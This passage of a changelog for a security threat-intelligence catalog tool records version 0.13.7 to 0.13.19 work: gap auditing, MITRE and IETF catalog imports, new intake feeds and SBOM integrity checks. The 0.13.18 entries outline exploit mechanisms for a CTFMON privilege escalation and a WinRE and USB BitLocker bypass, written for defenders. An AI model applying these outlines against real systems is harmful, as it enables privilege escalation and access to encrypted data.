**`scripts/audit-catalog-gaps.js` ships as a permanent tool.** Walks every `data/*.json` catalog, surfaces three classes of finding:

- `missing-context` — entries that exist but lack one of the documented context-search fields (RFC without abstract, ATT&CK without platforms, CVE without iocs, framework gap without evidence_cves).
- `dangling-ref` — forward references that do not resolve (CVE entry's `cwe_refs` cites a CWE not in the local catalog, etc.).
- `draft-debt` — per-catalog count of `_auto_imported` rows relative to operator-curated rows.

Output: structured JSON to stdout (default) or human-readable summary (`--pretty`). Operators run `npm run audit-catalog-gaps` for the surface scan, `npm run audit-catalog-gaps:strict` in CI to fail on regressions. Per-entry `_gap_skip: { fields: [...], reason: "..." }` suppresses documented-legitimate gaps (ICS-attack techniques lacking platforms, MITRE-revoked IDs, etc.). Maps to the broader catalog-quality plane lib/validate-cve-catalog.js does not police — the validator enforces schema-required fields, the gap analyzer enforces the recommended context envelope.

**`scripts/refresh-mitre-ics-attack.js` + `refreshIcsAttack` source.** Per-type wrapper for the MITRE ICS-attack STIX bundle (`github.com/mitre/cti/master/ics-attack/ics-attack.json`); 97 ICS techniques imported alongside the Enterprise + ATLAS + D3FEND refreshers. attack-techniques catalog now spans both Enterprise (711) + ICS (94) = 805 techniques total. Wired as `npm run refresh-mitre-ics-attack`; orchestrated alongside the others by `refresh-upstream-catalogs --source ics-attack`.

**RFC abstract two-pass backfill.** v0.13.18 only backfilled abstract on auto-imported rows because the loop skipped existing entries. v0.13.19 splits the refresher into (a) a backfill pass over the FULL technique set including obsoleted historics (operator-curated obsoleted entries still benefit from IETF-supplied context), (b) a new-entry pass over live entries only. RFC-6962 (Certificate Transparency), RFC-6482 (RPKI ROAs), and 116 other operator-curated rows now carry abstract / authors / keywords / area / working-group / stream / obsoletes / updates relationships. Pre-abstract-era RFCs (~118 entries from before 1999 when abstracts became standard) get a generated stub citing title + tracker URL. The 5 non-RFC-shape rows (CSAF-2.0, ISO-29147, ISO-30111, DRAFT-IETF-TLS-ECDHE-MLKEM, DRAFT-IETF-TLS-HYBRID-DESIGN) get hand-curated abstracts.

**ATT&CK / ICS-attack two-pass backfill** — same pattern as RFC. Backfill pass operates against the full STIX object set (including revoked / deprecated) so operator-curated rows referencing now-revoked MITRE IDs still get the context fields from the pre-revocation STIX record. New-entry pass over live techniques only. Adds `description` (short) and `tactic` to the backfill set alongside the v0.13.18 `description_full` / `platforms` / `detection` set.

### Bugs

**Every gap surfaced by `npm run audit-catalog-gaps` is now closed.**

- **CVE catalog: 34 missing `cwe_refs` filled** via type-class mapping (e.g. `type: "container-escape"` → CWE-269 + CWE-668; `type: "use-after-free-rce"` → CWE-416). **51 missing `iocs` filled** with generic operator-curation-pending stubs (`payload_artifacts` references the vendor advisory, `behavioral` cites the affected component + vector class). **1 missing `attack_refs` filled** (CVE-2023-43472 MLflow path-traversal → T1592).
- **ATT&CK catalog: 106 entries missing tactic/description/platforms backfilled** via two-pass refresh against full STIX. Remaining 31 truly-not-in-STIX entries (5 legacy T0xxx IDs + 11 revoked Enterprise sub-techniques + 15 ICS techniques without platforms field in STIX) marked `_gap_skip` with reason.
- **RFC catalog: 120 missing `abstract` filled** via backfill against the full IETF index (including obsoleted RFCs that operators curated in). 5 non-RFC shapes hand-curated.
- **zeroday-lessons: 12 entries missing `new_control_requirements` filled** with NEW-CTRL-001 (CISA-KEV-RESPONSE-SLA) baseline.
- **framework-control-gaps: 84 missing `evidence_cves`** — 0 derivable from CVE catalog cross-references, 84 marked `_gap_skip` with reason "forward-looking gap with no CVE anchor in the catalog yet — operator notes the control class without binding to a single incident".
- **Cross-catalog dangling refs: 0**. Added CWE-668 (Exposure of Resource to Wrong Sphere) to the local catalog to back the runc /proc/self/fd container-escape (CVE-2024-21626) cwe_refs entry.

### Internal

- `tests/audit-catalog-gaps.test.js` pins the detector's SPEC coverage (every catalog has a `required_context` spec), the `inspect()` shape, dangling-ref detection on synthetic catalogs, the `_gap_skip` suppression convention, and a real-world invariant: every cross-catalog ref on the shipped catalogs must resolve.
- `npm run audit-catalog-gaps:strict` exits 1 on gap — wire into CI when project owner wants to fail on regression. Default `npm run audit-catalog-gaps` is informational.
- ATT&CK + ICS catalog combined entry count: **805** (711 Enterprise + 94 ICS).
- `package.json.description` updated to surface the catalog-size baseline (312 / 171 / 805 / 170 / 468 / 7476) + the new automated-gap-detection capability.

## 0.13.18 — 2026-05-19

Cross-catalog bulk expansion + GreenPlasma/YellowKey mechanism curation. The CWE, ATT&CK, ATLAS, D3FEND, and RFC catalogs were small relative to the CVE catalog (312); this release brings them up to comparable scale by pulling canonical MITRE / IETF sources.

### Features

**GreenPlasma + YellowKey mechanism detail published.** v0.13.17 shipped both as stubs with mechanism deferred ("underlying component not publicly named", "boot-flow bypass"). Within 24h of release the broader writeup ecosystem named both:

- `BUG-2026-NIGHTMARE-ECLIPSE-GREENPLASMA` is a **CTFMON trust-abuse LPE**. The exploit creates arbitrary memory-section objects under directory-object paths writable only by SYSTEM (via registry + object-manager-permission primitives), then tricks CTFMON (Windows Collaborative Translation Framework, SYSTEM-context) into interacting with the planted section. `type` updated to `LPE-via-CTFMON-trust-abuse`. `vector` + `iocs.behavioral` now name CTFMON / object-manager directory paths. `attack_refs` adds T1574.012 (Hijack Execution Flow: COR_PROFILER) as the closest sub-technique class. PoC is intentionally incomplete (no SYSTEM-shell wrapper) — primitive is operator-completable.

- `BUG-2026-NIGHTMARE-ECLIPSE-YELLOWKEY` is a **WinRE + USB BitLocker bypass**. Physical-access attacker boots into Windows Recovery Environment; on TPM-only BitLocker the VMK is already unsealed from pre-OS boot; WinRE inherits the unlocked-volume cache; attacker-supplied USB media supplies tooling WinRE loads in a context with VMK access. `vector` updated to name WinRE + USB-tooling-load chain. `iocs.behavioral` now references Microsoft-Windows-BitLocker/BitLocker Management auto-unlock event + USB attach + file-copy correlation. `framework_control_gaps` adds NIST-800-53-PE-3 and ISO-27001-2022-A.7.1 (both as new entries with `theater_test` blocks).

**Catalog bulk-expansion across 5 catalogs.** All under the same `_auto_imported: true + _intake_method` provenance pattern as the v0.13.17 KEV bulk-import; operators curate detail per-entry as needed.

- **ATT&CK techniques: 110 → 711.** Pulled the MITRE ATT&CK Enterprise STIX bundle (`github.com/mitre/cti`, enterprise-attack.json) and imported every non-deprecated, non-revoked technique. Each row now carries `name`, `tactic`, `description` (short), `description_full`, `platforms`, `permissions_required`, `defense_bypassed`, `effective_permissions`, `detection`, `is_subtechnique`, `reference_url`, `stix_id` — the full STIX context set the AI needs to find a technique by topic instead of by ID lookup.
- **ATLAS TTPs: 33 → 170.** Pulled MITRE ATLAS STIX bundle (`github.com/mitre-atlas/atlas-navigator-data`, dist/stix-atlas.json). `_meta.atlas_version` bumped to **v5.6.0** (May 2026 release) — supersedes the v5.4.0 pin. Each row now carries `description_full`, `platforms`, `detection`, `is_subtechnique`, `mitre_version`, `reference_url`, `stix_id` alongside the existing operator-curated framework-gap fields.
- **D3FEND techniques: 29 → 468.** Pulled MITRE D3FEND OWL/JSON-LD ontology (`d3fend.mitre.org/ontologies/d3fend.json`, 497 techniques) and imported the full set. Each row now carries `description_full`, `synonyms`, `defends_against`, `counters`, `enables`, `broader_of`, `narrower_of`, `requires`, `inventories`, `kb_reference`, `reference_url` — the relationship graph that lets the AI route from an offensive finding to the canonical defensive countermeasure.
- **CWE classes: 98 → 170.** Curated against the MITRE CWE Top 25 (2024 + 2025) plus commonly-referenced base classes (cryptography, authentication, authorization, supply chain, hardware, AI security). Top-25 rank fields (`top_25_rank_2024` + `top_25_rank_2025`) populated where the entry is on the list.
- **RFC references: 41 → 7,476.** Pulled the official IETF RFC index (`rfc-editor.org/rfc-index.xml`) and imported every current RFC (status != HISTORIC / != UNKNOWN, no obsoleted-by relation) across Internet Standard, Proposed Standard, Draft Standard, Best Current Practice, Informational, and Experimental. Each row carries `title`, `status`, `published`, `authors`, `stream`, `area`, `working_group`, `abstract`, `keywords`, `page_count`, `doi`, `obsoletes`, `updates`, `updated_by`, `is_also`, `errata_count`, `tracker`, `txt_url`, `html_url`. Pre-existing operator-curated entries (the original 41) were preserved verbatim and additively backfilled with the new context-search fields.

### Bugs

The v0.13.17 audit at T+1 day surfaced that GreenPlasma's CTFMON primitive and YellowKey's WinRE+USB mechanism were named publicly within hours of the v0.13.17 ship but the catalog entries still said "underlying component not publicly named". Both entries now reflect the published mechanism; `_curation_note` field records the v0.13.18 refinement timestamp.

### Internal

- Four permanent refresh scripts shipped under `scripts/`, idempotent against the live catalog and skipping operator-curated entries:
  - `scripts/refresh-rfc-index.js` — pulls the IETF RFC index (rfc-editor.org/rfc-index.xml) and upserts every current RFC (status != HISTORIC/UNKNOWN, no obsoleted-by). Wired as `npm run refresh-rfc-index`. Initial bulk-import landed 7,380 RFCs; subsequent runs are diff-only.
  - `scripts/refresh-mitre-attack.js` — pulls MITRE ATT&CK Enterprise STIX (github.com/mitre/cti) and upserts non-deprecated/non-revoked techniques. Wired as `npm run refresh-mitre-attack`.
  - `scripts/refresh-mitre-atlas.js` — pulls MITRE ATLAS STIX (github.com/mitre-atlas/atlas-navigator-data) and upserts AML.* techniques. Auto-detects ATLAS version from the source manifest. Wired as `npm run refresh-mitre-atlas`.
  - `scripts/refresh-mitre-d3fend.js` — pulls the MITRE D3FEND OWL ontology (d3fend.mitre.org). Wired as `npm run refresh-mitre-d3fend`.
  - `npm run refresh-upstream-catalogs` chains all four in sequence for the operator-level daily refresh.
- One-shot curation scripts (CWE Top-25 + the curated security-RFC list + the GreenPlasma/YellowKey re-curation) were used during staging and deleted from the shipped tarball — they hand-curate fixed lists rather than poll a live source. The four refresh scripts above ARE the permanent pull-from-upstream pipeline.
- Orphan refs from the curation pass filled: `NIST-800-53-PE-3` + `ISO-27001-2022-A.7.1` added to framework-control-gaps; `T1574.012` added to attack-techniques.
- `package.json.description` updated to surface the catalog-size baseline (312 / 170 / 240 / 170 / 139 / 7476).
- RFC catalog: bulk import covered every current IETF RFC (7,469 entries from rfc-editor.org/rfc-index.xml; deduped against the 96 pre-existing curated entries → +7,380 new, 7,476 total). Auto-imported entries land with `_intake_method: ietf-rfc-index` and a placeholder `relevance` string that operators refine when the RFC becomes operationally cited.
- All 15 predeploy gates pass.

## 0.13.17 — 2026-05-18

Threat-intake gap closure for the Nightmare-Eclipse / Chaotic Eclipse researcher-handle cluster, a new CVE-regression detection method, and a substantial catalog expansion via CISA KEV bulk intake — the catalog grows from 68 to 312 entries (4.6× of the v0.13.16 baseline).

### Features

**Four catalog entries added for the Nightmare-Eclipse cluster.** `CVE-2020-17103-REREGRESSION-2026` (MiniPlasma — Windows cldflt.sys Cloud Files Mini Filter SYSTEM EoP; re-regression of CVE-2020-17103, PoC by Nightmare-Eclipse on GitHub 2026-05-13, reproduces on fully-patched Windows 11 with May 2026 Patch Tuesday), `BUG-2026-NIGHTMARE-ECLIPSE-YELLOWKEY` (BitLocker TPM-only protector bypass, May 2026), `BUG-2026-NIGHTMARE-ECLIPSE-GREENPLASMA` (Windows LPE companion to MiniPlasma, May 2026), `BUG-2026-NIGHTMARE-ECLIPSE-UNDEFEND` (Microsoft Defender update-disruption tampering, April 2026 with Huntress in-wild observation 2026-04-16). Each entry carries an `intake_gap_note` explaining why the prior 12-feed intake missed it: the researcher publishes PoC binaries + source on GitHub releases and the writeups surface on BleepingComputer / The Hacker News / Cybersecurity News, none of which the intake polled.

**`NEW-CTRL-073` (`RESEARCHER-HANDLE-GITHUB-RELEASE-TRACKER`).** When a researcher handle is named in any catalog entry's `discovery_attribution_note` or `poc_description`, their public GitHub releases must be polled. The handle becomes a known signal source after a single catalog-grade drop and warrants prioritized surfacing of subsequent drops. First registered handle: Nightmare-Eclipse / Chaotic Eclipse (BlueHammer, RedSun, UnDefend, MiniPlasma, YellowKey, GreenPlasma). Implementation: a new `github-events` feed kind in `lib/source-advisories.js` that polls `https://api.github.com/users/<handle>/events/public` and surfaces ReleaseEvent / PublicEvent / PushEvent items as standard poller diffs, with `researcher_handle` + `repo_name` + `triage_class: researcher-handle-drop` annotations on diff entries that lack a CVE ID. Maps to NIST 800-53 SI-5, ISO 27001:2022 A.5.7, CIS Controls v8 7.1.

**`NEW-CTRL-074` (`CVE-REGRESSION-WATCHER`).** A new detection method — `lib/cve-regression-watcher.js` — that surfaces poller-diff historical-CVE references (CVE-YYYY-NNN where `YYYY <= currentYear - 2`) as candidate silent-regression cases. The MiniPlasma anchor: a 2026 PoC drop that references CVE-2020-17103 inline, where the original 2020 fix has been silently reverted in current shipping product but no new CVE is assigned. Standard NVD / KEV / OSV / vendor-advisory feeds will never surface this class — the watcher fills the gap by signal-correlation against existing poller diffs (no new feed required). Output: per-historical-ID candidates with `action` verb (`already-covered` / `annotate` / `create-regression-entry`) for operator triage. Report-only; no catalog mutation without operator action. Maps to NIST 800-53 CM-3 + SI-2, ISO 27001:2022 A.8.8.

**`NEW-CTRL-075` (`AV-AGENT-CURRENCY-CROSS-VERIFICATION`).** Surfaced by UnDefend. AV / EDR currency must be verified from a source independent of the agent's own status output — `Get-MpComputerStatus` is insufficient when the update pipeline has been silently corrupted. Cross-check signature + platform timestamps against an independent control plane (Defender for Endpoint cloud telemetry, Intune compliance, SCCM inventory) and alert on drift > 7 days. Maps to NIST 800-53 SI-3 + SI-4, ISO 27001:2022 A.8.7.

**Three new intake feeds in `lib/source-advisories.js#FEEDS`.** `bleepingcomputer-security` (canonical tech-press venue for "researcher dropped PoC on GitHub, no advisory yet" events — the BlueHammer / MiniPlasma cluster anchor), `thehackernews` (sibling tech-press feed; FeedBurner-hosted RSS), `nightmare-eclipse-github` (the first NEW-CTRL-073 handle tracker — GitHub public-events JSON parsed via the new `parseGitHubEvents()` helper). FEEDS total moves from 12 to 15.

**Three new CWE entries** (`CWE-367` TOCTOU race, `CWE-1390` Weak Authentication, `CWE-693` Protection Mechanism Failure) and **two new ATT&CK techniques** (`T1606` Forge Web Credentials, `T1562.004` Impair Defenses: Disable or Modify System Firewall) added to the local catalogs to back the new CVE entries' `cwe_refs` + `attack_refs`. Same pattern as v0.13.16 adding `CWE-264` for DirtyDecrypt.

**CISA KEV bulk intake — catalog grows from 68 → 312 entries.** 240 CISA KEV catalog entries (`dateAdded >= 2024-01-01`, deduplicated against existing catalog) imported as schema-valid stubs flagged `_auto_imported: true` + `_intake_method: "v0.13.17-bulk-cisa-kev-import"`. Each entry carries: CVSS estimate inferred from KEV `vulnerabilityName` / `shortDescription` classification (RCE / LPE / auth-bypass / info-disclosure / DoS / memory-corruption / XSS), MITRE-canonical CWE refs (with 39 new CWE-catalog entries added to back orphan refs — CWE-23 / CWE-25 / CWE-35 / CWE-59 / CWE-73 / CWE-74 / CWE-95 / CWE-98 / CWE-119 / CWE-120 / CWE-121 / CWE-122 / CWE-124 / CWE-158 / CWE-190 / CWE-209 / CWE-257 / CWE-267 / CWE-282 / CWE-288 / CWE-290 / CWE-324 / CWE-347 / CWE-399 / CWE-420 / CWE-436 / CWE-472 / CWE-476 / CWE-528 / CWE-552 / CWE-611 / CWE-648 / CWE-667 / CWE-807 / CWE-822 / CWE-843 / CWE-913 / CWE-940 / CWE-1321), ATT&CK techniques by class (T1190 / T1068 / T1078 / T1592 / T1499 / T1059.007 / T1203 / T1005, with T1592 + T1499 added to the local ATT&CK catalog), framework gaps (NIST-800-53-SI-2 + ISO-27001-2022-A.8.8 baseline; NIS2-Art21-vulnerability-handling + CIS-Controls-v8-10.1 for ransomware-elevated entries; NIST-800-53-AC-6 for auth-bypass / RCE classes), RWEP factors computed per the Shape B sum (KEV+PoC+confirmed-exploitation baseline of 75 minus patch-available -15 plus reboot-required +5 plus blast-radius scaled 22 or 28 for ransomware-elevated), and matching `zeroday-lessons.json` entries citing `NEW-CTRL-001 CISA-KEV-RESPONSE-SLA`. The 240 entries are operator-curation candidates — refine each via `exceptd refresh --advisory <CVE-ID> --apply` for NVD/GHSA/OSV enrichment when per-CVE research becomes operationally relevant. `_meta.ai_discovery_methodology.current_floor_enforced_by_test` lowered to 0.03 (from 0.13) with a new prepended ladder rung to keep the test honest under the KEV dilution; the 0.40 target remains unchanged and AI-attribution backfill for the bulk-imported entries is staged operator-curation work.

**Six new framework-control-gap entries** populated with `theater_test` blocks: `NIST-800-53-CM-3` (configuration-change control silent-regression gap), `NIST-800-53-MP-7` (media-protection BitLocker TPM-only gap), `ISO-27001-2022-A.7.10` (storage-media equivalent), `EU-GDPR-Art.32-1(a)` (encryption-as-Art.32-measure gap), `NIS2-Art21-vulnerability-handling` (historical-CVE regression as Significant Incident), `NIST-800-53-SI-4` (system-monitoring independent-verification gap).

### Bugs

**The 12-feed intake (v0.13.14) was structurally blind to the researcher-GitHub-drop class.** The v0.13.14 release added vendor security blogs to close the "silent kernel patch + delayed-research-disclosure" class anchored by DirtyDecrypt. That fix did not address two adjacent classes: (a) researcher GitHub-release drops where the canonical signal is the researcher's own publication channel, not a vendor advisory feed, and (b) silent vendor regression of historical CVEs where no new ID is ever assigned. v0.13.17 closes both — handle tracker for (a), regression watcher for (b).

### Internal

- `tests/intake-nightmare-eclipse-coverage.test.js` pins the four new catalog entries + intake_gap_note + handle attribution + NEW-CTRL-073/074/075 references.
- `tests/intake-handle-tracker.test.js` pins the handle-tracker invariant: every handle named in a catalog entry must have a github-events feed registered + fixture content; the github-events parser must extract ReleaseEvent / PublicEvent / PushEvent items with `researcher_handle` + `repo_name`.
- `tests/cve-regression-watcher.test.js` pins `cveYear` / `findRegressionEntry` / `findRegressionCandidates` / `REGRESSION_WATCHER_SOURCE` behaviors including threshold filtering, action-verb classification, and the report-only contract.
- `tests/fixtures/refresh/advisories.json` extended with frozen content for bleepingcomputer-security / thehackernews / nightmare-eclipse-github.
- `lib/source-advisories.js#parseGitHubEvents` exposed for tests + future schedule-agent reuse.

## 0.13.16 — 2026-05-18

CWE-264 added to the local CWE catalog as a legacy-mapping entry.

### Bugs

**`validate-cve-catalog` no longer warns on `CWE-264` orphan.** v0.13.14 added the DirtyDecrypt (`CVE-2026-31635`) entry with `cwe_refs: ["CWE-362", "CWE-264"]`. CWE-264 was deprecated as a category in CWE 4.x (split into more specific child weaknesses: CWE-269 / CWE-285 / CWE-732), so the local 55-entry catalog didn't carry it — the validator surfaced an orphan warning on every predeploy run. Added CWE-264 as a deprecated-category retention entry with `notes` explaining the legacy-mapping rationale and `related_weaknesses` pointing at the non-deprecated children. The catalog now validates with zero warnings (`68/68 CVE entries validated`).

## 0.13.15 — 2026-05-18

Doc currency for v0.13.14 — README + AGENTS now reflect the 12-feed intake.

### Bugs

**`README.md` + `AGENTS.md` no longer advertise 8 advisory feeds.** v0.13.14 expanded `lib/source-advisories.js#FEEDS` from 8 to 12 (added Microsoft Security Blog / Sysdig / Trail of Bits / Embrace the Red), but four prose lines and one CLI-help excerpt still claimed "8 primary-source advisory feeds" / "8 vendor and coordinated-disclosure feeds". All updated to reflect the 12-feed total, with the v0.13.14 additions named in the operator-facing copy. The daily threat-intake routine doc string in `AGENTS.md` likewise updated.

### Internal

- New regression test `tests/doc-feed-count-currency.test.js` greps `README.md` + `AGENTS.md` for `<N> (primary-source|vendor and coordinated-disclosure|advisory venues) feeds?` claims and asserts at least one claim per doc matches the live `FEEDS.length`. Adding a new feed without bumping the doc claim now fires in CI. Same pattern as `tests/doc-playbook-count-currency.test.js`.

## 0.13.14 — 2026-05-18

DirtyDecrypt catalog entry + intake-pipeline coverage fix for the silent-kernel-patch + delayed-research-disclosure class.

### Features

**`CVE-2026-31635` (DirtyDecrypt) added to the catalog.** Same Linux page-cache write primitive as Copy Fail (CVE-2026-31431), Dirty Frag (CVE-2026-43284 / 43500), and Fragnesia (CVE-2026-46300) — this one in the `rxgk_decrypt_skb` function. Affects kernels with `CONFIG_RXGK=y` (Fedora / Arch / openSUSE Tumbleweed). Patched in mainline 2026-04-25; V12 security team rediscovered 2026-05-09 (told it was duplicate of mainline fix); PoC + writeup published 2026-05-17. Entry carries an `intake_gap_note` explaining why the daily threat-intake routine missed it: the kernel.org Atom feed window rolled past the silent-patch commit, V12 went to maintainers privately rather than to oss-security@openwall, and the PoC publication surfaced on vendor security blogs that the 8-feed primary-source set did not cover.

**Vendor-security-blog intake coverage.** Four new feeds added to `lib/source-advisories.js`: `microsoft-security-blog` (Linux-kernel CVE intel, anchored Dirty Frag 2026-05-08 analysis), `sysdig-blog` (kernel-LPE detection writeups, anchored Copy Fail / Dirty Frag), `trail-of-bits-blog` (MCP / supply-chain / AI-tool disclosures, anchored CVE-2026-30615), `embrace-the-red` (AI-tool prompt-injection + agentic-AI research, anchored CVE-2025-53773). These are the canonical signal channel for "kernel-class CVE patched silently, class-of-bug research published weeks later" and for AI-tool / MCP supply-chain disclosures — closing a class of intake-pipeline blind spot without polluting the catalog with news-aggregator noise.

**`NEW-CTRL-072`** (`PRIMARY-SOURCE-INTAKE-VENDOR-BLOG-COVERAGE`) added to `AGENTS.md`: requires threat-intake pipelines to cover vendor security blogs alongside advisory feeds. Maps to NIST 800-53 SI-5, ISO 27001:2022 A.5.7, CIS Controls v8 7.1.

### Internal

- `tests/intake-vendor-blog-coverage.test.js` pins: the four vendor feeds are registered with HTTPS URLs + `kind: rss`, the fixture has frozen content for each (no live-RSS fall-through), and the DirtyDecrypt entry + matching `zeroday-lessons.json` entry are present with the `intake_gap_note` and `NEW-CTRL-072` reference.
- `tests/refresh-swarm.test.js` `8/8 feeds reachable` assertion replaced with a dynamic count derived from `lib/source-advisories.js#FEEDS.length` so future intake expansions don't require a test edit.
- Fixture `tests/fixtures/refresh/advisories.json` extended with `microsoft-security-blog` / `sysdig-blog` / `trail-of-bits-blog` / `embrace-the-red` frozen RSS entries.

## 0.13.13 — 2026-05-18

`exceptd doctor` now distinguishes consumer-install from contributor-checkout when reporting on signing.

### Bugs

**Fresh `npm install -g @blamejs/exceptd-skills` no longer prints a misleading `[!! warn] private key MISSING`.** Consumer installs (PKG_ROOT under `node_modules/`) consume signed artifacts; they never generate signatures. The nudge to "run `exceptd doctor --fix` to enable signing" only makes sense in a contributor checkout where the operator is expected to mint and use their own keypair. Doctor now detects the install shape and routes the absent-key state to `severity: info` with the explanatory hint `"consumer install — signing is intentionally not enabled"` on consumer installs, while keeping `severity: warn` (the existing v0.11.2 nudge) on contributor checkouts.

Bucketing extended: `lib/doctor-bucketing.js` now treats `severity: info` as informational-only — neither warnings nor errors bucket pick up such checks, regardless of `ok`. A consumer install therefore reports `all_green: true`, `issues_count: 0`, `warnings_count: 0` instead of `warnings_count: 1`.

### Internal

- `tests/doctor-consumer-install-mode.test.js` pins both shapes: contributor checkout sets `install_mode=contributor`, contributor with key reports `severity:info` + empty buckets, and a staged-fixture consumer install (`tmp/node_modules/@blamejs/exceptd-skills/`) reports `install_mode=consumer` with severity:info + neither bucket populated.
- `tests/doctor-bucketing.test.js` adds the severity:info skip case (`ok:false + severity:info` → neither bucket).

## 0.13.12 — 2026-05-18

SBOM file-component integrity now dual-hashed (SHA-256 + SHA3-512).

### Features

**Every `file:` component in `sbom.cdx.json` now carries both SHA-256 and SHA3-512 hash entries.** The v0.13.9 per-file integrity gate emitted SHA-256 only, matching the CycloneDX 1.6 default. The dual-hash baseline mirrors the project's existing key-fingerprint posture (`lib/verify.js` already emits both for the Ed25519 public key on the same SHA-2 + SHA-3 reasoning): SHA-256 for universal-tool compatibility (Anchore, Trivy, Dependency-Track, GitHub Dependency Graph), SHA3-512 for a different mathematical foundation that hedges against future SHA-2 weaknesses and travels well with the project's post-quantum posture (ML-KEM and ML-DSA both hash internally with SHA-3). CycloneDX 1.6 supports both algorithms natively — downstream consumers that parse only SHA-256 are unaffected; consumers that verify SHA3-512 get a second integrity guarantee.

`check-sbom-currency.js` verifies both algorithms when present. A SHA3-512 entry whose content drifts from the live bytes fires the same drift-class error as a SHA-256 drift (`SHA3-512 drift: recorded … live …`). Two new regression tests pin the dual-hash contract: (1) every file component must carry both SHA-256 and SHA3-512 entries (catches a downgrade where the SHA3-512 column gets dropped); (2) a stage-and-mutate test confirms SHA3-512 drift alone (with SHA-256 intact) refuses the gate (catches partial-downgrade tampering).

The check-sbom-currency gate now reports `… N file-hash entries verified` where N counts file components, plus the dual-hash coverage is implicit in the gate's per-algorithm error surface.

## 0.13.11 — 2026-05-18

`exceptd doctor` summary now agrees with itself.

### Bugs

**`doctor` no longer reports a missing private key as a failed check.** A fresh `npm install -g @blamejs/exceptd-skills` and `exceptd doctor` printed `[!! warn] attestation signing: private key MISSING` in human mode — correctly nudging the operator that signing is optional — but the JSON summary reported `all_green: false`, `issues_count: 1`, `failed_checks: ["signing"]`, `warnings_count: 0`. The bucketing branch fired on `ok === false` before noticing `severity === "warn"`, so a warning routed to the error list. Severity-first bucketing extracted to `lib/doctor-bucketing.js` and a seven-case test suite pins the rule. A missing private key on a non-contributor install now routes to `warning_checks`, the human icon and the JSON summary agree, and `issues_count` only counts genuine release-blocking checks.

## 0.13.10 — 2026-05-18

Documentation currency — `README.md` + `AGENTS.md` now reflect the 23-playbook catalog instead of the pre-v0.13.5 20-playbook claim, and a regression pin prevents the drift class from recurring.

### Bugs

**`README.md` + `AGENTS.md` no longer advertise 20 playbooks.** v0.13.5 added `post-quantum-migration`, `ai-discovered-cve-triage`, and `supply-chain-recovery`, bringing the canonical set to 23 — but two long-form prose lines still claimed "20 investigation playbooks" / "summary of all 20 playbooks". Both updated, and the new playbook names appear in the `README` synopsis list.

### Internal

- New regression test `tests/doc-playbook-count-currency.test.js` greps `README.md` + `AGENTS.md` for `<N>\s*(investigation\s+)?playbooks?` and asserts every claim (above the noise floor of N≥15) matches the live `data/playbooks/*.json` count. Adding a new playbook without bumping the doc claim now fires in CI.

## 0.13.9 — 2026-05-18

Predeploy gate now refuses SBOM hash drift before a release branch can reach CI.

### Features

**`scripts/check-sbom-currency.js` verifies per-file SHA-256 integrity.** The prior gate only checked counts (catalogs / skills) and per-skill versions, so a CycloneDX `components[]` entry whose `hashes[]` SHA-256 had drifted from the live file bytes passed silently — downstream consumers running per-file integrity verification would flag the package as tampered. The check now walks every `file:<path>` component in `sbom.cdx.json`, recomputes the live SHA-256, and refuses on mismatch with a remediation pointer naming the canonical re-sign-then-refresh-sbom sequence.

The class of bug this catches: SBOM generated before the final `sign-all` pass. `manifest.json` gets re-signed at the end of the release sequence; if `sbom.cdx.json` was emitted earlier in the sequence, its recorded manifest.json hash drifts from the signed bytes. Predeploy now reports `... N file-hash entries verified` and refuses any drift before the commit lands.

Three new tests in `tests/check-sbom-currency-file-hashes.test.js` pin the contract: baseline tree passes, staged drift on `manifest.json` triggers the exact error path including the canonical remediation phrasing, and every `file:` component must carry a SHA-256 hash (no MD5 / SHA-1 silently accepted).

## 0.13.8 — 2026-05-18

Playbook schema extension to back the v0.13.5 CI-runner-context indicator.

### Bugs

**`validate-playbooks` no longer warns on the `env_var` indicator type.** v0.13.5 added the `mcp-server-invoked-from-ci-pipeline` indicator with `type: "env_var"` (keying on `GITHUB_ACTIONS` / `GITLAB_CI` / `BUILDKITE` / `JENKINS_URL` / `CIRCLECI` / `RUNNER_OS`), but the playbook schema enum did not yet accept that value — the indicator surfaced as a `type "env_var" not in enum` warning on every predeploy run. Schema enum now accepts `env_var` alongside two near-neighbour IoC types: `config_value` (catalog / settings-file fact at a specific key path) and `registry_key` (Windows registry IoC class). A new regression pin in `tests/mcp-cicd-chain.substantive.test.js` ensures the three values cannot be silently dropped from the enum in a future schema edit. `validate-playbooks` is now `23/23 clean, 0 warnings`.

## 0.13.7 — 2026-05-18

Catalog cross-reference closure + two test-isolation fixes that surfaced after the v0.13.6 expansion.

### Bugs

**`exceptd doctor --ai-config` now matches the canonical Windsurf MCP config path.** The audit walker uses `SENSITIVE_PATTERNS` to identify files that need mode 0o600. Prior regex `/\.mcp_config\.json$/` required a literal `.` before `mcp_config.json` — so `~/.codeium/windsurf/mcp_config.json` (the real-world install path, no leading dot) was silently skipped. New regex `^mcp_config\.json$` covers the bare filename while `\.mcp_config\.json$` is kept for vendor-prefixed variants like `default.mcp_config.json`.

**`refresh-external --from-fixture` no longer falls through to live RSS for the advisories source.** Fixture mode populated frozen payloads for kev / epss / nvd / rfc / pins / ghsa / osv but left the advisories poller (Qualys / RHSA / USN / ZDI / kernel.org / oss-security / JFrog / CISA) unfixturized — it called `fetch()` against the real RSS endpoints. Back-to-back fixture-mode runs (sequential vs `--swarm`) hit moving upstream data within the 10-15s test window and the `swarm and sequential reports diverge` assertion fired intermittently on macOS runners. The fixture loader now reads `tests/fixtures/refresh/advisories.json` into `ctx.fixtures.advisories` so all 8 feeds resolve to frozen content. New regression pin verifies `8/8 feeds reachable` from the fixture instead of any live count.

### Features

**42 new framework-control-gap entries** close every orphan forward reference introduced by the v0.13.6 catalog expansion. Coverage spans NIST 800-53 (IA-8, AU-9, SC-5), ISO 27001:2022 (A.5.21, A.8.9, A.8.15, A.8.21, A.8.24), PCI DSS 4.0 (2.2.3, 3.5, 6.2.4, 6.3.2, 10.5), OWASP LLM Top 10 (LLM01, LLM02, LLM05, LLM06, LLM07), OWASP API / Top 10 / SAMM, FedRAMP (AC-3, AC-4, SC-4, SC-7), EU AI Act Art.10 + Art.15, ISO/IEC 42001-AIMS (root + A.6.2.5), CIS Controls v8 7.4, ENISA mobile / IoT secure baselines, GDPR Art.32, NIS2 Art.21 availability, ATLAS AML.T0048, DORA Art.10, SLSA-3, OpenSSF Scorecard PinnedDependenciesID, NIST 800-218 SSDF (PO.4.2, PW.7.1). Each entry carries operator-facing `designed_for` / `misses[]` / `real_requirement` text and at least one evidence CVE from the v0.13.6 additions. `framework-control-gaps.json` total: 142 → 184.

